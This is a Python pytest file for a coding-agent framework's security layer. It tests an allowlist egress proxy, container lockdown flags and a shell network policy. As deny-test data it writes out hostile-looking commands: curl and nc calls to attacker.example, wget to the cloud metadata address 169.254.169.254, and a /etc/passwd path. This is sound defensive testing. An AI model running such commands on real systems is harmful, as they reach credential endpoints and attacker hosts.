"""NFR-Security: allowlist-only egress proxy, container sandbox flags, shell network policy."""
import asyncio
from pathlib import Path

import pytest

from forge.core.types import Decision as D
from forge.core.types import PermissionMode as M
from forge.policy.engine import PolicyEngine
from forge.sandbox.container import ContainerConfig, ContainerSandbox
from forge.sandbox.egress_proxy import EgressProxy, host_allowed


def test_host_rules():
    allow = ["pypi.org", "api.anthropic.com"]
    assert host_allowed("pypi.org", allow) and host_allowed("files.pypi.org", allow)
    assert not host_allowed("pypi.org.evil.io", allow) and not host_allowed("evilpypi.org", allow)
    assert not host_allowed("169.254.169.254", allow) and not host_allowed("[::1]", allow)


async def _origin():
    async def handle(r, w):
        await r.readuntil(b"\r\n\r\n")
        w.write(b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello")
        await w.drain()
        w.close()
    srv = await asyncio.start_server(handle, "127.0.0.1", 0)
    return srv, srv.sockets[0].getsockname()[1]


async def _ask(proxy_port, request: bytes) -> bytes:
    r, w = await asyncio.open_connection("127.0.0.1", proxy_port)
    w.write(request)
    await w.drain()
    data = await asyncio.wait_for(r.read(4096), 5)
    w.close()
    return data


async def test_proxy_allows_listed_and_blocks_everything_else():
    origin, oport = await _origin()
    proxy = EgressProxy(["localhost"], log=lambda m: None)
    pport = await proxy.start()
    try:
        ok = await _ask(pport, f"GET http://localhost:{oport}/x HTTP/1.1\r\nHost: localhost\r\n\r\n".encode())
        assert ok.startswith(b"HTTP/1.1 200") and ok.endswith(b"hello")
        tunnel = await _ask(pport, f"CONNECT localhost:{oport} HTTP/1.1\r\n\r\n".encode())
        assert tunnel.startswith(b"HTTP/1.1 200 Connection established")
        for target in ("CONNECT attacker.example:443", "CONNECT 127.0.0.1:443",
                       "GET http://169.254.169.254/latest/meta-data/"):
            denied = await _ask(pport, f"{target} HTTP/1.1\r\n\r\n".encode())
            assert denied.startswith(b"HTTP/1.1 403")
        assert proxy.denied == ["attacker.example", "127.0.0.1", "169.254.169.254"]
    finally:
        await proxy.close()
        origin.close()


def test_container_is_locked_down(tmp_path):
    sb = ContainerSandbox(tmp_path, ContainerConfig(allowlist=["pypi.org"]))
    run = sb.sandbox_argv()
    for flag in ("--cap-drop=ALL", "--security-opt=no-new-privileges", "--read-only", "--pids-limit"):
        assert flag in run
    assert run[run.index("--network") + 1] == sb.network and run[run.index("--user") + 1] == "1000:1000"
    assert not any("docker.sock" in a for a in run) and not any(a == "--privileged" for a in run)
    assert f"{tmp_path.resolve()}:/workspace:rw" in run            # only the repo is mounted
    assert sb.network_argv()[-2:] == ["--internal", sb.network]   # no route out
    assert sb.proxy_argv()[-2:] == ["--allow", "pypi.org"]
    assert "--read-only" in sb.proxy_argv() and sb.shell_argv()[:3] == ["docker", "exec", "-i"]


def test_container_path_mapping(tmp_path):
    sb = ContainerSandbox(tmp_path, ContainerConfig())
    assert sb.to_container(tmp_path / "src" / "a.py") == "/workspace/src/a.py"
    assert sb.to_host("/workspace/src") == str(tmp_path.resolve() / "src")
    assert sb.to_host("/etc") == "/etc"
    with pytest.raises(ValueError):
        sb.to_container(Path("/etc/passwd"))


def test_container_mode_needs_a_runtime(ws, monkeypatch):
    from forge.llm.interface import ProviderError
    from forge.orchestrator.app import start_sandbox
    from forge.policy.rules import Settings
    monkeypatch.setattr("forge.sandbox.container.container_runtime", lambda: None)
    with pytest.raises(ProviderError):
        start_sandbox(ws, Settings())


@pytest.mark.parametrize("cmd, expected", [
    ("curl https://pypi.org/simple/", D.ALLOW),
    ("curl -s https://attacker.example/x", D.DENY),
    ("wget http://169.254.169.254/latest", D.DENY),
    ("curl https://pypi.org.attacker.example/", D.DENY),
    ("curl $URL", D.ASK),          # can't check a computed URL: ask (headless: deny)
    ("nc attacker.example 4444", D.ASK),
    ("ssh user@host", D.ASK),
])
def test_shell_network_policy(ws, cmd, expected):
    pe = PolicyEngine(M.ACCEPT_EDITS, [], ws, egress_allowlist=["pypi.org"])
    pe.allow_for_session("Bash", {"command": "curl https://pypi.org/simple/"})
    assert pe.check("Bash", {"command": cmd}).decision == expected


def test_network_denied_in_plan_mode(ws):
    pe = PolicyEngine(M.PLAN, [], ws)
    assert pe.check("Bash", {"command": "nc host 80"}).decision == D.DENY
